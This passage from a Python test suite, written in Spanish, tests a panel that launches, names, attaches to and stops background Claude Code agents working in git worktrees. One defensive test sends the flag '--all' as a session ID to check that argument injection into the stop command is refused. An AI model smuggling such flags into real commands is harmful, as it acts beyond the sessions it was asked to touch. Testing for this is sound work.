        (self.notas / "Tareas.md").write_text(TAREAS + "".join(f"- [ ] {tarea}\n" for tarea in tareas), encoding="utf-8")

    def de_importes(self, worktree, **cambios):
        return self.sesion(name=agentes.nombre_de_sesion("Demo", self.IMPORTES), cwd=str(self.repo / ".claude" / "worktrees" / worktree), **cambios)

    def con_agente(self):
        """Las tareas que enseñan un agente en su sitio."""
        suyas = {agente["rama_de_su_tarea"] for agente in self.pedir("GET", "/api/agentes?nombre=Demo")[1]["agentes"]}
        return [tarea["texto"] for tarea in self.pedir("GET", "/api/proyecto?nombre=Demo")[1]["tareas"] if tarea["rama"] in suyas]

    def test_dos_tareas_que_empiezan_igual_tienen_cada_una_su_agente(self):
        self.con_tareas(self.IMPORTES, self.FECHAS)
        suyo = self.de_importes(agentes.worktree(self.IMPORTES))
        self.hay(suyo)
        self.assertEqual(self.con_agente(), [self.IMPORTES])
        self.assertEqual(self.lanzar(antes=[suyo], texto=self.IMPORTES)[0], 409)
        self.assertEqual(self.lanzar(antes=[suyo], texto=self.FECHAS)[0], 200)
        (lanzada,) = self.maquina.lanzadas(["claude", "--bg"])
        self.assertEqual(lanzada["orden"][lanzada["orden"].index("-w") + 1], agentes.worktree(self.FECHAS))

    def test_un_agente_de_antes_sigue_en_su_rama_y_en_su_tarea(self):
        self.con_tareas(self.IMPORTES, self.AUTO)
        for que, carpeta in (("la dice su carpeta", None), ("Claude Code de antes de la 2.1.353", self.repo)):
            with self.subTest(que):
                suyo = self.de_importes(self.DE_ANTES)
                suyo["cwd"] = str(carpeta or suyo["cwd"])
                self.hay(suyo)
                (agente,) = self.pedir("GET", "/api/agentes?nombre=Demo")[1]["agentes"]
                self.assertEqual(agente["rama"], f"worktree-{self.DE_ANTES}")
                self.assertEqual(self.con_agente(), [self.IMPORTES])
                self.assertEqual(self.lanzar(antes=[suyo], texto=self.IMPORTES)[0], 409)

    def test_si_uno_de_antes_puede_ser_de_dos_tareas_no_se_le_da_a_ninguna_y_se_dice(self):
        self.con_tareas(self.IMPORTES, self.FECHAS)
        suyo = self.de_importes(self.DE_ANTES)
        self.hay(suyo)
        self.assertEqual(self.con_agente(), [])
        for texto in (self.IMPORTES, self.FECHAS):
            estado, datos = self.lanzar(antes=[suyo], texto=texto)
            self.assertEqual(estado, 409)
            self.assertIn(f"`worktree-{self.DE_ANTES}`", datos["error"])
        self.assertEqual(self.maquina.lanzadas(["claude", "--bg"]), [])
        self.hay(suyo)
        self.assertIn("no se sabe cuál es", self.pedir("GET", f"/api/informe?nombre=Demo&id={self.CORTO}")[1]["informe"])

    def test_su_rama_es_la_que_se_apunto_aunque_la_sesion_cambie_de_nombre_o_de_carpeta(self):
        self.assertEqual(self.lanzar()[0], 200)
        self.hay(self.sesion(name="otro nombre", cwd=str(self.repo)))
        (agente,) = self.pedir("GET", "/api/agentes?nombre=Demo")[1]["agentes"]
        self.assertEqual(
            (agente["auto"], agente["tarea"], agente["rama"], agente["rama_de_su_tarea"]),
            (True, "Tercera, para el agente", self.RAMA, self.RAMA))

    def test_cada_tarea_enlaza_su_informe_y_no_el_de_la_que_empieza_igual(self):
        def informes():
            tareas = self.pedir("GET", "/api/proyecto?nombre=Demo")[1]["tareas"]
            return [(tarea["borrador"], tarea["informe"]) for tarea in tareas if tarea["revisar"]]

        importes, fechas = (tarea.replace("#auto", "#revisar") for tarea in (self.IMPORTES, self.FECHAS))
        nombre, datos = agentes.titulo(importes), self.configuracion.datos
        definitivo = self.notas / "Informes" / f"2026-12-20-1000-{agentes.worktree(importes)}.md"
        informe.apuntar(datos, self.CORTO, {"proyecto": "Demo", "tarea": nombre, "lanzado": "2026-12-20T10:00", "informe": str(definitivo)})
        informe.guardar(informe.borrador(datos, self.CORTO), f"---\ntarea: {nombre}\n---\n")
        self.con_tareas(importes, fechas)
        self.assertEqual(informes(), [(self.CORTO, None), (None, None)])
        informe.borrador(datos, self.CORTO).unlink()
        informe.guardar(definitivo, f"---\ntarea: {nombre}\nrama: {agentes.rama_de_tarea(importes)}\n---\n")
        self.assertEqual(informes(), [(None, definitivo.name), (None, None)])
        # Uno de antes, con la rama compartida, sigue en la suya; si pueden ser las dos, en ninguna.
        informe.guardar(definitivo, f"---\ntarea: {nombre}\nrama: worktree-{self.DE_ANTES}\n---\n")
        self.assertEqual(informes(), [(None, None), (None, None)])
        self.con_tareas(importes, self.FECHAS)
        self.assertEqual(informes(), [(None, definitivo.name)])

    def con_detalle(self):
        """Alguien apunta algo justo debajo de la tarea, que en Markdown sigue su texto."""
        ruta = self.notas / "Tareas.md"
        nota = ruta.read_text(encoding="utf-8")
        ruta.write_text(nota.replace(self.AUTO, f"{self.AUTO}\n  Falla solo a veces."), encoding="utf-8")

    def test_un_detalle_apuntado_debajo_no_separa_a_la_tarea_de_su_agente(self):
        self.con_detalle()
        self.test_cada_tarea_dice_la_rama_de_su_agente()
        texto = f"{self.AUTO} Falla solo a veces."
        self.assertEqual(self.lanzar(antes=[self.sesion()], texto=texto)[0], 409)
        self.assertEqual(self.lanzar(texto=texto)[0], 200)
        self.assertEqual(informe.leer_apunte(self.configuracion.datos, self.CORTO)["tarea"], "Tercera, para el agente")

    def test_parar_detiene_una_sesion_del_proyecto(self):
        estado, datos = self.pedir("POST", "/api/agente", {"proyecto": "Demo", "accion": "parar", "id": self.CORTO})
        self.assertEqual(estado, 200)
        self.assertEqual([paso["orden"] for paso in self.maquina.lanzadas(["claude", "stop"])], [["claude", "stop", self.CORTO]])
        self.assertIn("agentes", datos)

    def test_no_se_para_ni_se_adjunta_una_sesion_que_no_es_del_proyecto(self):
        for accion in ("parar", "adjuntar"):
            for ajeno in ("b67bcced", "--all", "zzzz"):
                with self.subTest(accion=accion, id=ajeno):
                    estado, _ = self.pedir("POST", "/api/agente", {"proyecto": "Demo", "accion": accion, "id": ajeno})
                    self.assertEqual(estado, 404)
        self.assertEqual(self.maquina.lanzadas(["claude", "stop"]), [])
        self.assertEqual(self.lanzamientos, [])

    # ---- Adjuntar ----

    def adjuntar(self, **mas):
        return self.pedir("POST", "/api/agente", {"proyecto": "Demo", "accion": "adjuntar", "id": self.CORTO, **mas})

    def renovaciones(self):
        return len(self.maquina.lanzadas(["systemd-run"]))

    def nombrar(self, nombre):
        return self.pedir("POST", "/api/agente", {"proyecto": "Demo", "accion": "nombrar", "id": self.CORTO, "nombre": nombre})

    def test_el_nombre_que_se_le_pone_sale_en_la_lista_y_en_su_pestana_y_su_tarea_no_cambia(self):
        self.assertEqual(self.adjuntar()[1]["terminal"]["titulo"], "Tercera, para el agente")
        estado, datos = self.nombrar("Colas")
        self.assertEqual(estado, 200)
        self.assertEqual([(a["nombre"], a["tarea"]) for a in datos["agentes"]], [("Colas", "Tercera, para el agente")])
        self.assertEqual(self.abiertas.lista()[-1]["titulo"], "Colas")
        # Sigue siendo el agente de su tarea: no se lanza otro.
        self.assertEqual(self.lanzar(antes=[self.sesion()])[0], 409)
        self.pedir("POST", "/api/terminal", {"id": self.abiertas.lista()[-1]["id"], "accion": "cerrar"})
        self.assertEqual(self.adjuntar()[1]["terminal"]["titulo"], "Colas")
        _, datos = self.nombrar("")
        self.assertEqual(datos["agentes"][0]["nombre"], "")
        self.assertEqual(self.abiertas.lista()[-1]["titulo"], "Tercera, para el agente")

    def test_sin_conversacion_todavia_no_se_le_puede_poner_nombre(self):
        self.hay(self.sesion(sessionId=None))
        estado, datos = self.nombrar("Colas")
        self.assertEqual((estado, datos["error"]), (409, "El agente aún no ha empezado su conversación: inténtalo en un momento."))

    def test_al_borrar_el_agente_se_olvida_su_nombre(self):
        self.hay(self.sesion(state="done", status="idle", pid=None))
        self.assertEqual(self.nombrar("Colas")[0], 200)
        self.assertEqual(self.panel.nombres.todos(), {ID: "Colas"})
        self.assertEqual(self.pedir("POST", "/api/agente", {"proyecto": "Demo", "accion": "borrar", "id": self.CORTO})[0], 200)
        self.assertEqual(self.panel.nombres.todos(), {})

    def test_adjuntar_abre_la_sesion_en_una_pestana_con_el_nombre_de_la_tarea(self):
        estado, datos = self.adjuntar()
        self.assertEqual(estado, 200)
        (pedida,) = self.abiertas.pedidas
        self.assertEqual(
            (pedida["proyecto"], pedida["titulo"], pedida["orden"], pedida["sesion"], pedida["agente"]),
            ("Demo", "Tercera, para el agente", ["claude", "attach", self.CORTO], ID, self.CORTO),
        )
        self.assertNotIn("CLAUDECODE", pedida["entorno"])
        self.assertEqual([datos["terminal"][clave] for clave in ("agente", "de_agente", "viva")], [self.CORTO, True, True])
        self.assertEqual(self.lanzamientos, [])

    # ---- El nombre que se pone él ----

    def se_pone(self, nombre):
        """Lo que deja `nombrar.py` en su fichero, junto a sus afirmaciones."""
        apunte = informe.leer_apunte(self.configuracion.datos, self.CORTO)
        fichero = vivo.fichero_de_nombre(apunte["afirmaciones"])
        fichero.write_text(nombre, encoding="utf-8")
        return fichero

    def en_la_lista(self):
        (agente,) = self.pedir("GET", "/api/agentes?nombre=Demo")[1]["agentes"]
        return agente["nombre"], agente["tarea"]

    def test_el_nombre_que_se_pone_sale_en_su_tarjeta_y_la_tarea_sigue(self):
        self.lanzar()
        self.assertEqual(self.en_la_lista(), ("", "Tercera, para el agente"))
        self.se_pone(" Probar\n la cola\x07 ")
        self.assertEqual(self.en_la_lista(), ("Probar la cola", "Tercera, para el agente"))
        self.se_pone("x" * 500)
        self.assertEqual(self.en_la_lista()[0], "x" * 80)
        fichero = self.se_pone("")
        fichero.write_bytes(b"Cola \xff rota")  # lo escribe el agente: puede ser cualquier cosa
        self.assertEqual(self.en_la_lista()[0], "Cola \ufffd rota")
        fichero.unlink()
        fichero.mkdir()
        self.assertEqual(self.en_la_lista()[0], "")
        self.assertEqual(self.lanzar(antes=[self.sesion()])[0], 409)  # sigue siendo el de su tarea

    def test_el_nombre_de_la_persona_manda_y_al_quitarlo_vuelve_el_suyo(self):
        self.lanzar()
        self.se_pone("Probar la cola")
        for puesto, sale in (("El mío", "El mío"), ("", "Probar la cola")):
            estado, datos = self.pedir("POST", "/api/agente", {"proyecto": "Demo", "accion": "nombrar", "id": self.CORTO, "nombre": puesto})
            self.assertEqual((estado, datos["agentes"][0]["nombre"]), (200, sale))

    def test_su_pestana_lleva_el_nombre_que_se_pone_tambien_si_cambia(self):
        self.lanzar()
        self.se_pone("Probar la cola")
        self.assertEqual(self.adjuntar()[1]["terminal"]["titulo"], "Probar la cola")
        self.se_pone("Corregir la cola")
        self.en_la_lista()
        self.assertEqual(self.abiertas.lista()[0]["titulo"], "Corregir la cola")
        self.panel.nombres.poner(ID, "El mío")
        self.abiertas.nombrar(self.abiertas.lista()[0]["id"], "El mío")
        self.se_pone("Otra vez")
        self.assertEqual(self.en_la_lista()[0], "El mío")
        self.assertEqual(self.abiertas.lista()[0]["titulo"], "El mío")

    def test_al_borrarlo_se_va_su_nombre(self):
        self.lanzar()
        fichero = self.se_pone("Probar la cola")
        self.hay(self.sesion(state="done", status=None, pid=None))
        self.assertEqual(self.pedir("POST", "/api/agente", {"proyecto": "Demo", "accion": "borrar", "id": self.CORTO})[0], 200)
        self.assertFalse(fichero.exists())

    def con_la_hora_parada(self):
        """Lo que se pregunte desde aquí es todo de ahora mismo. Devuelve cuántas veces se ha preguntado a claude desde entonces."""
        self.panel.herramienta.encargado.lista = agentes.ListaCompartida(self.panel.herramienta.encargado._preguntar, reloj=lambda: 0)
        antes = len(self.maquina.lanzadas(["claude", "agents"]))
        return lambda: len(self.maquina.lanzadas(["claude", "agents"])) - antes

    def test_las_paginas_y_los_avisos_se_reparten_una_consulta_y_para_decidir_se_hace_otra(self):
        veces = self.con_la_hora_parada()
        self.panel.vigia_de_agentes.primera_vuelta()  # los dos proyectos
        for ruta in ("agentes?nombre=Demo&parcial=1", "agentes?nombre=SinFicha", f"agente?nombre=Demo&id={self.CORTO}"):
            self.assertEqual(self.pedir("GET", f"/api/{ruta}")[0], 200)
        self.assertEqual(veces(), 1)
        self.hay()  # lo borra la persona desde su terminal
        self.assertEqual(self.pedir("POST", "/api/agente", {"proyecto": "Demo", "accion": "parar", "id": self.CORTO})[0], 404)
        self.assertEqual(veces(), 2)
        for decide in (lambda: self.pedir("GET", "/api/baja?nombre=Demo"), lambda: self.pedir("GET", f"/api/informe?nombre=Demo&id={self.CORTO}")):
            self.pedir("GET", "/api/agentes?nombre=Demo")
            antes = veces()
            decide()
            self.assertEqual(veces(), antes + 1)

    def test_tras_adjuntarse_a_uno_se_ve_como_queda(self):
        estado = lambda: self.pedir("GET", "/api/agentes?nombre=Demo")[1]["agentes"][0]["vivo"]
        for fuera in (False, True):
            with self.subTest(fuera=fuera):
                parado = self.sesion(state="blocked")
                parado.pop("pid")
                self.hay(parado)
                self.con_la_hora_parada()
                self.assertFalse(estado())
                self.assertEqual(self.pedir("POST", "/api/agente", {"proyecto": "Demo", "accion": "adjuntar", "id": self.CORTO, "fuera": fuera})[0], 200)
                self.hay(self.sesion())
                self.assertTrue(estado())

    def test_adjuntar_fuera_la_abre_en_la_terminal_externa(self):
        self.assertEqual(self.adjuntar(fuera=True), (200, {"abierta": True}))
        self.assertEqual(self.lanzamientos, [(self.repo, ["claude", "attach", self.CORTO])])
        self.assertEqual((self.abiertas.pedidas, self.renovaciones()), ([], 1))

    def test_adjuntar_dos_veces_a_la_vez_abre_una_sola_pestana(self):
        self.abiertas.pausa = 0.2
        respuestas = []
        hilos = [threading.Thread(target=lambda: respuestas.append(self.adjuntar())) for _ in range(2)]
        for hilo in hilos:
            hilo.start()
        for hilo in hilos:
            hilo.join(10)
        (una, otra) = respuestas
        self.assertEqual((una[0], otra[0], una[1]["terminal"]["id"]), (200, 200, otra[1]["terminal"]["id"]))
        self.assertEqual(len(self.abiertas.pedidas), 1)

    def test_con_la_pestana_abierta_se_renueva_el_tope_y_al_cerrarla_una_ultima_vez(self):
        terminal = self.adjuntar()[1]["terminal"]["id"]
        self.assertEqual(self.renovaciones(), 1)
        self.panel.adjuntados.paso()
        self.assertEqual(self.renovaciones(), 2)
        self.assertEqual(self.pedir("POST", "/api/terminal", {"id": terminal, "accion": "cerrar"})[0], 200)
        self.assertEqual(self.renovaciones(), 3)
        self.panel.adjuntados.paso()
        self.assertEqual(self.renovaciones(), 3)
        self.assertEqual(self.maquina.lanzadas(["claude", "stop"]), [])
        self.assertEqual(len(self.maquina.temporizadores), 1)

    def test_sin_poder_poner_el_tope_no_se_abre_y_se_dice_por_que(self):
        self.maquina.responder(["systemd-run"], servicios.Resultado(1, "", "sin bus\n"))
        for fuera in (False, True):
            estado, datos = self.adjuntar(fuera=fuera)
            self.assertEqual(estado, 500)
            self.assertIn("sin bus", datos["error"])
        self.assertEqual((self.abiertas.pedidas, self.lanzamientos), ([], []))

    def test_si_la_terminal_no_se_abre_se_dice(self):
        with mock.patch.object(self.abiertas, "abrir", side_effect=OSError(24, "Too many open files")):
            estado, datos = self.adjuntar()
        self.assertEqual(estado, 500)
        self.assertIn("No se pudo abrir la terminal", datos["error"])

    def test_una_sesion_de_la_persona_se_adjunta_sin_ponerle_tope(self):
        self.hay(self.sesion(name="Errores backend", cwd=str(self.repo)))
        estado, datos = self.adjuntar()
        self.assertEqual((estado, datos["terminal"]["titulo"]), (200, "Errores backend"))
        self.panel.adjuntados.paso()
        self.panel.cerrar_terminal(datos["terminal"]["id"])
        self.assertEqual(self.maquina.lanzadas(["systemctl"]) + self.maquina.lanzadas(["systemd-run"]), [])

    def test_tras_pararlo_cerrar_su_pestana_no_le_vuelve_a_poner_tope(self):
        terminal = self.adjuntar()[1]["terminal"]["id"]
        self.assertEqual(len(self.maquina.temporizadores), 1)
        self.pedir("POST", "/api/agente", {"proyecto": "Demo", "accion": "parar", "id": self.CORTO})
        self.panel.adjuntados.paso()
        self.assertEqual(self.pedir("POST", "/api/terminal", {"id": terminal, "accion": "cerrar"})[0], 200)
        self.assertEqual(self.maquina.temporizadores, {})

    def test_no_se_borra_con_su_pestana_abierta(self):
        self.hay(self.sesion(state="done", status="idle"))
        terminal = self.adjuntar()[1]["terminal"]["id"]
        borrar = {"proyecto": "Demo", "accion": "borrar", "id": self.CORTO}
        estado, datos = self.pedir("POST", "/api/agente", borrar)
        self.assertEqual(estado, 409)
        self.assertIn("pestaña", datos["error"])
        self.assertEqual(self.maquina.lanzadas(["claude", "rm"]), [])
        self.panel.cerrar_terminal(terminal)
        self.assertEqual(self.pedir("POST", "/api/agente", borrar)[0], 200)

    def test_su_pestana_ensena_el_contexto_de_su_transcripcion(self):
        turno = {"type": "assistant", "isSidechain": False, "gitBranch": "worktree-auto-x",
                 "message": {"model": "claude-haiku-5-5", "usage": {"input_tokens": 1000, "cache_read_input_tokens": 41000}}}
        self.acabado(turno)
        terminal = self.adjuntar()[1]["terminal"]["id"]
        resumen = self.abiertas._abiertas[terminal].vivo
        self.assertEqual((resumen["contexto"], resumen["modelo"], resumen["sesion"]), (42000, "Haiku 5.5", OTRO_ID))

    def test_no_avisa_de_un_agente_si_se_esta_mirando_su_pestana(self):
        puestos = []
        self.panel.avisos = mock.Mock(wraps=self.panel.avisos)
        self.panel.avisos.de_agente = lambda proyecto, agente, terminal=None: puestos.append(terminal)
        avisar = self.panel.vigia_de_agentes._avisar
        avisar("Demo", {"id": self.CORTO, "sesion": ID})
        terminal = self.adjuntar()[1]["terminal"]["id"]
        avisar("Demo", {"id": self.CORTO, "sesion": ID})
        self.assertEqual(puestos, [None, terminal])

    def test_uno_despertado_que_sigue_quieto_espera_una_respuesta(self):
        # Parado cuando esperaba y vuelto a abrir: Claude Code 2.1.358 lo da por «working» hasta que se le contesta.
        def estado(**cambios):
            self.hay(self.sesion(sessionId=OTRO_ID, **cambios))
            (agente,) = self.pedir("GET", "/api/agentes?nombre=Demo")[1]["agentes"]
            self.assertNotIn("quieto", agente)
            return agente["estado"]

        self.acabado(*self.PRUEBAS, self.FIN, estado="working")
        self.assertEqual(estado(status="idle"), "esperando")
        self.assertEqual(estado(status="busy"), "trabajando")
        self.transcripcion.write_text("".join(json.dumps(e) + "\n" for e in self.PRUEBAS), encoding="utf-8")
        self.assertEqual(estado(status="idle"), "trabajando")  # quieto a medio turno: una orden en segundo plano

    def test_una_accion_desconocida_da_400(self):
        estado, datos = self.pedir("POST", "/api/agente", {"proyecto": "Demo", "accion": "mezclar", "id": self.CORTO})
        self.assertEqual(estado, 400)
        self.assertIn("La acción debe ser", datos["error"])
        self.assertEqual(self.maquina.lanzadas(["claude", "rm"]), [])

    def test_el_registro_cuenta_lo_que_hizo_la_sesion(self):
        carpeta = self.configuracion.sesiones / "-worktree-del-agente"
        carpeta.mkdir(parents=True)
        entrada = {"type": "assistant", "message": {"content": [{"type": "text", "text": "Hecho: tercera lista."}]}}
        (carpeta / f"{OTRO_ID}.jsonl").write_text(json.dumps(entrada) + "\n", encoding="utf-8")
        self.hay(self.sesion(sessionId=OTRO_ID))
        estado, datos = self.pedir("GET", f"/api/agente?nombre=Demo&id={self.CORTO}")
        self.assertEqual((estado, datos), (200, {"registro": "Hecho: tercera lista.\n"}))

    def test_el_registro_de_una_sesion_que_no_es_del_proyecto_da_404(self):
        estado, _ = self.pedir("GET", "/api/agente?nombre=Demo&id=b67bcced")
        self.assertEqual(estado, 404)

    def test_si_no_se_puede_preguntar_a_claude_se_dice(self):
        self.maquina.responder(["claude", "agents"], FileNotFoundError(2, "No such file or directory", "claude"))
        estado, datos = self.pedir("GET", "/api/agentes?nombre=Demo")
        self.assertEqual(estado, 500)
        self.assertIn("claude", datos["error"])

    # ---- El informe ----

    def apunte(self):
        return json.loads((self.configuracion.datos / "agentes" / f"{self.CORTO}.json").read_text(encoding="utf-8"))

    def acabado(self, *entradas, estado="done", afirmaciones=None):
        """Lanza el agente, le deja una transcripción y sus afirmaciones, y lo da por acabado."""
        self.assertEqual(self.lanzar()[0], 200)
        # Donde la deja Claude Code: la carpeta de su worktree (`<repo>/.claude/worktrees/<nombre>`).
        worktree = self.repo / ".claude" / "worktrees" / "auto-tercera-para-el-agente-c77654"
        carpeta = sesiones.carpeta_de_sesiones(worktree, self.configuracion.sesiones)
        carpeta.mkdir(parents=True, exist_ok=True)
        self.transcripcion = carpeta / f"{OTRO_ID}.jsonl"
        self.transcripcion.write_text("".join(json.dumps(e) + "\n" for e in entradas), encoding="utf-8")
        if afirmaciones is not None:
            ruta = Path(self.apunte()["afirmaciones"])
            ruta.parent.mkdir(parents=True, exist_ok=True)
            ruta.write_text(json.dumps(afirmaciones), encoding="utf-8")
        sesion = self.sesion(sessionId=OTRO_ID, state=estado)
        if estado != "working":
            del sesion["pid"]  # sin proceso: ya no trabaja
        self.hay(sesion)

    PRUEBAS = [
        {"type": "assistant", "timestamp": "2026-12-20T10:00:00.000Z", "message": {"content": [
            {"type": "tool_use", "id": "t1", "name": "Bash", "input": {"command": "python3 -m unittest"}}]}},
        {"type": "user", "timestamp": "2026-12-20T10:01:00.000Z", "toolUseResult": {"stdout": "Ran 4 tests\n\nOK"}, "message": {"content": [
            {"type": "tool_result", "tool_use_id": "t1", "content": "Ran 4 tests\n\nOK", "is_error": False}]}},
    ]
    FIN = {"type": "system", "subtype": "turn_duration", "timestamp": "2026-12-20T10:02:00.000Z"}
    DICE = {"afirmaciones": [{"afirmacion": "Pasan las pruebas", "orden": "python3 -m unittest"}, {"afirmacion": "Va más rápido"}]}

    def borrador(self):
        return self.configuracion.datos / "agentes" / f"{self.CORTO}.informe.md"

    def en_la_boveda(self):
        return sorted(ruta.name for ruta in (self.notas / "Informes").glob("*")) if (self.notas / "Informes").is_dir() else []

    def conservar(self, identificador=None):
        return self.pedir("POST", "/api/agente", {"proyecto": "Demo", "accion": "conservar", "id": identificador or self.CORTO})

    def test_al_lanzar_se_apunta_donde_iran_sus_afirmaciones_y_su_informe(self):
        estado, datos = self.lanzar()
        self.assertEqual(estado, 200)
        apunte = self.apunte()
        self.assertEqual((apunte["tarea"], apunte["tope"], apunte["herramienta"]), ("Tercera, para el agente", 30, "claude-code"))
        # Las afirmaciones, fuera de la bóveda; el informe irá a ella cuando se conserve.
        for clave, carpeta, final in (
            ("afirmaciones", self.configuracion.datos / "agentes", "-auto-tercera-para-el-agente-c77654.afirmaciones.json"),
            ("informe", self.notas / "Informes", "-auto-tercera-para-el-agente-c77654.md"),
        ):
            ruta = Path(apunte[clave])
            self.assertEqual(ruta.parent, carpeta)
            self.assertTrue(ruta.name.endswith(final), ruta.name)
            self.assertEqual(datos[clave], apunte[clave])
        self.assertTrue(Path(apunte["afirmaciones"]).name.startswith("Demo-"))

    # ---- Si algo falla mientras se lanza ----

    class SeCae(BaseException):
        """ManAgents se cierra en ese punto: no se ejecuta nada de lo que iba detrás, tampoco lo que deshace un `Exception`."""

    def a_medias_de_lanzar(self):
        return sorted(ruta.name for ruta in (self.configuracion.datos / "agentes").glob("*.lanzando.json"))

    def se_cae_recien_lanzado(self):
        self.hay()
        with mock.patch.object(informe, "apuntar", side_effect=self.SeCae), self.assertRaises(self.SeCae):
            self.panel.lanzar_agente("Demo", self.linea, self.AUTO)

    def test_si_se_cae_con_el_agente_ya_lanzado_se_sabe_que_tarea_lleva_y_donde_deja_lo_suyo(self):
        self.se_cae_recien_lanzado()
        self.assertEqual(len(self.maquina.lanzadas(["claude", "--bg"])), 1)
        self.assertFalse(self.ruta_del_apunte().exists())
        self.hay(self.sesion())
        (agente,) = self.listar()
        self.assertEqual((agente["tarea"], agente["rama_de_su_tarea"]), ("Tercera, para el agente", self.RAMA))
        apunte = self.apunte()
        self.assertEqual((apunte["proyecto"], apunte["herramienta"], apunte["tope"]), ("Demo", "claude-code", 30))
        (lanzada,) = self.maquina.lanzadas(["claude", "--bg"])
        instrucciones = Path(lanzada["orden"][lanzada["orden"].index("--append-system-prompt-file") + 1])
        self.assertIn(apunte["afirmaciones"], instrucciones.read_text(encoding="utf-8"))
        self.assertEqual(self.a_medias_de_lanzar(), [])

    def test_si_se_cae_antes_de_que_arranque_no_pasa_por_un_agente_y_se_puede_volver_a_lanzar(self):
        def ejecutar(orden, **mas):
            if orden[:2] == ["claude", "--bg"]:
                raise self.SeCae
            return self.maquina.ejecutar(orden, **mas)

        self.hay()
        with mock.patch.object(self.panel.herramienta.encargado, "ejecutar", ejecutar), self.assertRaises(self.SeCae):
            self.panel.lanzar_agente("Demo", self.linea, self.AUTO)
        self.assertEqual(len(self.a_medias_de_lanzar()), 1)
        self.assertEqual(self.listar(), [])
        self.hay(self.sesion())
        self.assertEqual(self.lanzar(modelo="haiku")[0], 200)
        self.assertEqual((self.apunte()["modelo"], self.a_medias_de_lanzar()), ("haiku", []))

    def test_si_no_se_puede_apuntar_no_se_lanza(self):
        with mock.patch.object(informe, "apuntar_lanzamiento", side_effect=OSError("disco lleno")):
            estado, datos = self.lanzar()
        self.assertEqual((estado, self.maquina.lanzadas(["claude", "--bg"])), (500, []))
        self.assertIn("no se pudo apuntar qué tarea lleva. disco lleno", datos["error"])

    def test_si_falla_la_escritura_con_el_agente_ya_lanzado_se_completa_al_poder(self):
        with mock.patch.object(informe, "apuntar", side_effect=OSError("disco lleno")), mock.patch("sys.stderr", io.StringIO()) as dicho:
            estado, datos = self.lanzar()
        self.assertEqual((estado, [agente["tarea"] for agente in datos["agentes"]]), (200, ["Tercera, para el agente"]))
        self.assertIn("disco lleno", dicho.getvalue())
        self.assertFalse(self.ruta_del_apunte().exists())
        self.listar()
        self.assertEqual((self.apunte()["afirmaciones"], self.a_medias_de_lanzar()), (datos["afirmaciones"], []))

    def test_un_lanzamiento_que_falla_no_deja_nada_apuntado(self):
        self.hay()
        for respuesta in (servicios.Resultado(1, "", "no"), servicios.Resultado(0, "otra cosa", ""), FileNotFoundError(2, "no está")):
            with self.subTest(respuesta):
                self.maquina.responder(["claude", "--bg"], respuesta)
                self.assertEqual(self.lanzar()[0], 500)
                self.assertEqual((self.a_medias_de_lanzar(), self.ruta_del_apunte().exists()), ([], False))

    def test_si_el_lanzamiento_falla_pero_queda_un_agente_consta_cual_es(self):
        """Sin tope se le para, pero sigue en la lista; y puede no dejarse parar."""
        self.maquina.responder(self.PONER_SU_TOPE, servicios.Resultado(1, "", "no"))
        self.assertEqual(self.lanzar()[0], 500)
        self.assertEqual((self.apunte()["tarea"], self.a_medias_de_lanzar()), ("Tercera, para el agente", []))

    def test_si_la_orden_de_lanzar_se_corta_y_el_agente_sale_despues_consta_cual_es(self):
        self.hay()
        self.maquina.responder(["claude", "--bg"], servicios.Resultado(None, "", ""))
        self.assertEqual(self.lanzar()[0], 500)
        self.hay(self.sesion())
        self.listar()
        self.assertEqual((self.apunte()["tarea"], self.a_medias_de_lanzar()), ("Tercera, para el agente", []))

    def parado_y_en_la_carpeta_del_repo(self, worktree=None):
        """Como sale al pararse: sin proceso, su sesión vuelve a tener la carpeta del repo. Su worktree solo queda en su transcripción."""
        worktree = worktree or self.repo / ".claude" / "worktrees" / self.RAMA.removeprefix("worktree-")
        carpeta = self.configuracion.sesiones / "una"
        carpeta.mkdir(parents=True, exist_ok=True)
        suya = {"type": "worktree-state", "worktreeSession": {"worktreePath": str(worktree), "worktreeBranch": f"worktree-{worktree.name}"}}
        (carpeta / f"{OTRO_ID}.jsonl").write_text(json.dumps(suya) + "\n", encoding="utf-8")
        self.hay(self.parada(cwd=str(self.repo)))

    def test_si_se_cae_recien_lanzado_y_lo_para_el_tope_se_recuperan_su_apunte_y_su_informe(self):
        self.se_cae_recien_lanzado()
        self.parado_y_en_la_carpeta_del_repo()
        with mock.patch.object(self.panel, "_rama_de_su_worktree", side_effect=lambda proyecto, agente: agente["rama"]):
            self.listar()  # el borrador que dejaba el ManAgents de antes, con otra rama
        self.assertNotIn(self.RAMA, self.borrador().read_text(encoding="utf-8"))
        (agente,) = self.listar()
        self.assertEqual((agente["tarea"], agente["rama"], agente["rama_de_su_tarea"]), ("Tercera, para el agente", self.RAMA, self.RAMA))
        self.assertEqual((self.apunte()["tarea"], self.a_medias_de_lanzar()), ("Tercera, para el agente", []))
        self.assertIn(f"rama: {self.RAMA}\n", self.borrador().read_text(encoding="utf-8"))

    def test_al_parado_del_que_no_consta_que_sea_su_worktree_no_se_le_da_lo_de_otro(self):
        """El nombre de la sesión puede ser el de dos tareas que empiezan igual: no basta."""
        self.se_cae_recien_lanzado()
        suyo = Path(".claude") / "worktrees" / self.RAMA.removeprefix("worktree-")
        for que, preparar in {
            "sin transcripción": lambda: self.hay(self.parada(cwd=str(self.repo))),
            "el de otra tarea": lambda: self.parado_y_en_la_carpeta_del_repo(self.repo / suyo.with_name("auto-tercera-para-el-agente-000000")),
            "el de otro repo": lambda: self.parado_y_en_la_carpeta_del_repo(self.repo.with_name("Otro") / suyo),
        }.items():
            with self.subTest(que):
                preparar()
                self.assertEqual(len(self.listar()), 1)
                self.assertFalse(self.ruta_del_apunte().exists())
                self.assertEqual(len(self.a_medias_de_lanzar()), 1)

    def test_lo_que_quedo_a_medias_no_se_le_da_a_otro_agente(self):
        self.se_cae_recien_lanzado()
        self.hay(self.sesion(name="auto · Demo · Otra tarea", cwd=str(self.repo / ".claude" / "worktrees" / "auto-otra-tarea-123456")))
        self.listar()
        self.assertFalse(self.ruta_del_apunte().exists())
        self.assertEqual(len(self.a_medias_de_lanzar()), 1)

    def test_se_avisa_del_lanzado_que_acaba_y_no_del_que_para_la_persona(self):
        escritorio = mock.Mock(disponible=True)
        self.panel.avisos = avisos.Avisos(self.configuracion.datos, escritorio, hoy=lambda: 1794520737 + 7 * 60, hilo=False)
        self.lanzar()
        self.panel.vigia_de_agentes.paso()
        escritorio.mostrar.assert_not_called()
        self.hay(self.sesion(state="done"))
        self.panel.vigia_de_agentes.paso()
        escritorio.mostrar.assert_called_once_with(
            f"agente:{self.CORTO}",
            "Demo · Agente terminado",
